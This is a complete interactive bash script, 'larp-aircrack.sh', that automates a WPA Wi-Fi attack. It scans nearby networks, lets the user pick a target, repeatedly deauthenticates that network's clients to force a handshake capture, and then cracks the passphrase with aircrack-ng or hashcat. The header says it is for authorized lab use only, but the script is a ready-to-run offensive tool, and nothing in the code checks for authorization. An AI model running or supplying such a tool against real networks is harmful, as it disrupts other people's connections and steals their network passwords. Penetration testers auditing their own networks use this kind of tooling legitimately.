#!/usr/bin/env bash
#
# larp-aircrack.sh - capture a WPA handshake and crack it with the aircrack-ng suite.
#
# Lab / authorized testing use only, on a network you own or have written
# permission to test. Capturing handshakes and deauthing clients on networks
# you don't control is illegal.
# Requires: aircrack-ng suite (airodump-ng, aireplay-ng, aircrack-ng, airmon-ng)
# and iw. Must run as root.
#
set -o pipefail

VERSION="1.0.0"
PROG=${0##*/}

# ---------- styling (only when stderr is a terminal) ----------
if [[ -t 2 && -z ${NO_COLOR:-} ]]; then
  B=$'\e[1m' D=$'\e[2m' R=$'\e[0m'
  RED=$'\e[31m' GRN=$'\e[32m' YEL=$'\e[33m' CYN=$'\e[36m'
else
  B= D= R= RED= GRN= YEL= CYN=
fi

info() { printf '%s::%s %s\n' "$CYN" "$R" "$*" >&2; }
warn() { printf '%s!!%s %s\n' "$YEL" "$R" "$*" >&2; }
die()  { printf '%sxx%s %s\n' "$RED" "$R" "$*" >&2; exit 1; }

# progress PID LOGFILE ENGINE - spin a one-line status (elapsed + the tool's own
# rate/percent scraped from LOGFILE) while PID runs. Keeps the tools' raw output
# off the screen but still shows the user that work is happening.
progress() {
  local pid=$1 log=$2 eng=$3 i=0 start=$SECONDS sp='|/-\' extra eta txt
  while kill -0 "$pid" 2>/dev/null; do
    txt=$(tr '\r' '\n' <"$log" 2>/dev/null)
    if [[ "$eng" == aircrack ]]; then
      extra=$(grep -aoE '[0-9]+/[0-9]+ keys tested \([0-9.]+ k/s\)' <<<"$txt" | tail -1)
      eta=$(grep -a 'Time left:' <<<"$txt" | tail -1 | sed -E 's/.*Time left:[[:space:]]*/eta /; s/[[:space:]]+[0-9.]+%[[:space:]]*$//; s/[[:space:]]+$//')
    else
      extra=$(grep -aE 'Progress[.]*:' <<<"$txt" | tail -1 | sed -E 's/.*Progress[.]*:[[:space:]]*/progress /')
      eta=$(grep -aE '^Time\.Estimated.*\(.*\)' <<<"$txt" | tail -1 | sed -E 's/.*\(([^)]*)\).*/eta \1/')
    fi
    printf '\r%s::%s cracking %s  %ds  %s  %s\e[K' "$CYN" "$R" "${sp:i++%4:1}" "$((SECONDS - start))" "$extra" "$eta" >&2
    sleep 0.5
  done
  printf '\r\e[K' >&2
}

usage() {
  cat <<USAGE
${B}${PROG}${R} ${D}v${VERSION}${R} - capture a WPA handshake and crack it

${B}USAGE${R}
  sudo ${PROG}

${B}DESCRIPTION${R}
  Interactive. Lists the wireless interfaces that support monitor mode, puts
  the one you pick into monitor mode, scans for nearby networks, and lets you
  choose a target. It then captures the WPA handshake while sending deauth
  bursts (showing progress each round), stopping automatically once the
  handshake is seen, and finally cracks it against a wordlist you supply.
  Press Ctrl+C at any point to abort; monitor mode is torn down on exit.

${B}NOTE${R}
  Authorized testing only, on a network you control.
USAGE
}

case "${1:-}" in
  -h|--help)    usage; exit 0 ;;
  -V|--version) echo "$PROG $VERSION"; exit 0 ;;
  "")           ;;
  *)            die "unknown option: $1 (try --help)" ;;
esac

# ---------- cleanup ----------
cleanup() {
  info "cleaning up…"
  [[ -n "${MON_IFACE:-}" ]] && airmon-ng stop "$MON_IFACE" &>/dev/null
  rm -f /tmp/airmon.log /tmp/capture.log /tmp/deauth.log /tmp/hcx.log /tmp/crack.log /tmp/scan_output* /tmp/cap_* 2>/dev/null
}
trap cleanup EXIT

# ---------- checks ----------
[[ $EUID -eq 0 ]] || { warn "this needs root"; usage; exit 1; }
for cmd in airodump-ng aireplay-ng aircrack-ng airmon-ng iw; do
  command -v "$cmd" >/dev/null 2>&1 || die "'$cmd' not found - install aircrack-ng and iw"
done

printf '%b\n' "${B}${PROG}${R} ${D}v${VERSION}${R} - WPA handshake capture & crack"

# ---------- 1. choose a monitor-capable interface ----------
info "looking for monitor-capable wireless interfaces…"
ALL_IFACES=() MON_CAPABLE=()
while read -r dev phy; do
  ALL_IFACES+=("$dev")
  # 'monitor' appears under "Supported interface modes" when the driver supports
  # it. Match the bare word (bullet/spacing varies across iw versions/locales).
  iw phy "$phy" info 2>/dev/null | grep -qiw monitor && MON_CAPABLE+=("$dev")
done < <(iw dev | awk '/^phy#/{phy="phy"substr($1,5)} /Interface/{print $2, phy}')

if [[ ${#MON_CAPABLE[@]} -eq 0 ]]; then
  [[ ${#ALL_IFACES[@]} -eq 0 ]] && die "no wireless interfaces found (is a WiFi adapter connected?)"
  warn "couldn't confirm monitor support via 'iw phy'; listing all wireless interfaces"
  MON_CAPABLE=("${ALL_IFACES[@]}")
fi

printf '\n%b\n' "${B}Monitor-capable interfaces:${R}"
for i in "${!MON_CAPABLE[@]}"; do
  printf '  %s) %s\n' "$((i + 1))" "${MON_CAPABLE[$i]}"
done

if [[ ${#MON_CAPABLE[@]} -eq 1 ]]; then
  IFACE="${MON_CAPABLE[0]}"
  info "using the only candidate: $IFACE"
else
  read -rp "Select interface number: " n
  [[ "$n" =~ ^[0-9]+$ ]] && (( n >= 1 && n <= ${#MON_CAPABLE[@]} )) || die "invalid selection"
  IFACE="${MON_CAPABLE[$((n - 1))]}"
fi

# ---------- 2. start monitor mode ----------
info "starting monitor mode on $IFACE…"
airmon-ng start "$IFACE" &>/tmp/airmon.log
sleep 2
# Identify the monitor interface by its type, not by parsing airmon-ng's text
# (name/format varies: wlan0mon, mon0, phy-prefixed, etc.)
MON_IFACE=$(iw dev | awk '/Interface/{i=$2} /type monitor/{print i; exit}')
[[ -n "$MON_IFACE" ]] || die "failed to start monitor mode (see /tmp/airmon.log)"
info "monitor mode active on ${GRN}$MON_IFACE${R}"
sleep 2

# ---------- 3. scan networks ----------
info "scanning for networks on 2.4 + 5 GHz (15s)…"
# --band abg hops all bands; airodump only scans 2.4 GHz (bg) by default.
airodump-ng --band abg "$MON_IFACE" -w /tmp/scan_output &>/dev/null &
SCAN_PID=$!
sleep 15
kill "$SCAN_PID" 2>/dev/null
wait "$SCAN_PID" 2>/dev/null

# Parse CSV. airodump columns: BSSID,first,last,channel,speed,privacy,cipher,
#   auth,power,beacons,iv,lanip,id-len,ESSID,key  -> we want 1,4,6,14.
# ponytail: an ESSID containing a comma would shift fields; rare, not handled.
trim() { local s="$1"; s="${s#"${s%%[![:space:]]*}"}"; printf '%s' "${s%"${s##*[![:space:]]}"}"; }
NETWORKS=()
while IFS=',' read -r BSSID _ _ CH _ ENC _ _ _ _ _ _ _ ESSID _; do
  BSSID=$(trim "$BSSID")
  [[ "$BSSID" =~ ^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$ ]] || continue
  CH=$(trim "$CH"); ENC=$(trim "$ENC"); ESSID=$(trim "$ESSID")
  [[ -z "$ESSID" ]] && ESSID="(hidden)"
  NETWORKS+=("$BSSID|$CH|$ESSID|$ENC")
done < <(sed -n '/^Station MAC/q;p' /tmp/scan_output*.csv 2>/dev/null)

[[ ${#NETWORKS[@]} -eq 0 ]] && die "no networks found (move closer to an AP and retry)"

printf '\n%b\n' "${B}Available networks:${R}"
printf "%-3s %-25s %-5s %-10s %s\n" "NUM" "ESSID" "CH" "ENC" "BSSID"
for i in "${!NETWORKS[@]}"; do
  IFS='|' read -r BSSID CH ESSID ENC <<<"${NETWORKS[$i]}"
  printf "%-3s %-25s %-5s %-10s %s\n" "$((i + 1))" "$ESSID" "$CH" "$ENC" "$BSSID"
done

read -rp "Select target network number: " t
[[ "$t" =~ ^[0-9]+$ ]] && (( t >= 1 && t <= ${#NETWORKS[@]} )) || die "invalid selection"
IFS='|' read -r TARGET_BSSID TARGET_CH TARGET_ESSID TARGET_ENC <<<"${NETWORKS[$((t - 1))]}"
info "target: ${B}$TARGET_ESSID${R} (BSSID $TARGET_BSSID, channel $TARGET_CH)"
read -rp "Press Enter to start capture & deauth (Ctrl+C aborts)…" _

# ---------- 4. capture handshake + deauth with progress ----------
CAP_PREFIX="/tmp/cap_${TARGET_BSSID//:/_}"
CAP_FILE="${CAP_PREFIX}-01.cap"   # airodump appends -01 to the prefix
rm -f "${CAP_PREFIX}"*

info "capturing on channel $TARGET_CH…"
airodump-ng -c "$TARGET_CH" --bssid "$TARGET_BSSID" -w "$CAP_PREFIX" "$MON_IFACE" >/tmp/capture.log 2>&1 &
AIRO_PID=$!
sleep 3

ROUNDS=20
captured=0
for ((r = 1; r <= ROUNDS; r++)); do
  if grep -q "WPA handshake: $TARGET_BSSID" /tmp/capture.log 2>/dev/null; then
    captured=1; break
  fi
  info "round $r/$ROUNDS - deauthing clients of $TARGET_BSSID, waiting for handshake…"
  aireplay-ng --deauth 5 -a "$TARGET_BSSID" "$MON_IFACE" >/tmp/deauth.log 2>&1
  sleep 3
done
kill "$AIRO_PID" 2>/dev/null
wait "$AIRO_PID" 2>/dev/null

if [[ $captured -eq 1 ]] || grep -q "WPA handshake: $TARGET_BSSID" /tmp/capture.log 2>/dev/null; then
  info "${GRN}✓ WPA handshake captured${R}"
else
  warn "no handshake seen after $ROUNDS rounds - aircrack-ng will still try the capture"
fi

[[ -f "$CAP_FILE" ]] || die "no capture file generated ($CAP_FILE) - try again"

# ---------- 5. crack ----------
printf '\n%b\n' "${B}Cracking engine:${R}"
printf '  1) aircrack-ng\n  2) hashcat (mode 22000)\n'
read -rp "Select engine [1]: " engine
engine=${engine:-1}
[[ "$engine" == 1 || "$engine" == 2 ]] || die "invalid selection"

read -rp "Enter absolute path to wordlist: " WORDLIST
[[ -f "$WORDLIST" ]] || die "wordlist not found: $WORDLIST"

PASS=""
if [[ "$engine" == 1 ]]; then
  info "cracking with aircrack-ng…"
  KEYFILE="${CAP_PREFIX}.key"
  # -l writes the found passphrase to a file, -b scopes to our AP so aircrack
  # never stops to ask which network to attack. Output -> log; we scrape it.
  aircrack-ng -b "$TARGET_BSSID" -w "$WORDLIST" -l "$KEYFILE" "$CAP_FILE" &>/tmp/crack.log &
  cp=$!
  progress "$cp" /tmp/crack.log aircrack
  wait "$cp" 2>/dev/null
  [[ -s "$KEYFILE" ]] && PASS=$(<"$KEYFILE")
else
  command -v hashcat        >/dev/null 2>&1 || die "'hashcat' not found - install it or choose aircrack-ng"
  command -v hcxpcapngtool  >/dev/null 2>&1 || die "'hcxpcapngtool' (hcxtools) not found - needed to convert the capture for hashcat"
  HC_FILE="${CAP_PREFIX}.hc22000"
  HC_POT="${CAP_PREFIX}.potfile"
  info "converting capture to hashcat 22000 format…"
  hcxpcapngtool -o "$HC_FILE" "$CAP_FILE" >/tmp/hcx.log 2>&1
  [[ -s "$HC_FILE" ]] || die "no hashes extracted (handshake may be incomplete) - see /tmp/hcx.log"
  info "cracking with hashcat mode 22000…"
  hashcat -m 22000 --potfile-path "$HC_POT" --status --status-timer 2 "$HC_FILE" "$WORDLIST" &>/tmp/crack.log &
  cp=$!
  progress "$cp" /tmp/crack.log hashcat
  wait "$cp" 2>/dev/null
  # --show prints "<hash>:<password>"; the hc22000 hash uses '*' not ':', so the
  # passphrase is everything after the last colon.
  line=$(hashcat -m 22000 --potfile-path "$HC_POT" --show "$HC_FILE" 2>/dev/null | tail -1)
  [[ -n "$line" ]] && PASS="${line##*:}"
fi

if [[ -n "$PASS" ]]; then
  printf '\n%b\n'   "${GRN}${B}================= KEY FOUND =================${R}"
  printf '  %b\n'   "ESSID    : $TARGET_ESSID"
  printf '  %b\n'   "BSSID    : $TARGET_BSSID"
  printf '  %b\n'   "Password : ${B}${GRN}${PASS}${R}"
  printf '%b\n'     "${GRN}${B}============================================${R}"
else
  warn "password not found - the passphrase isn't in this wordlist (or the handshake was incomplete)"
fi
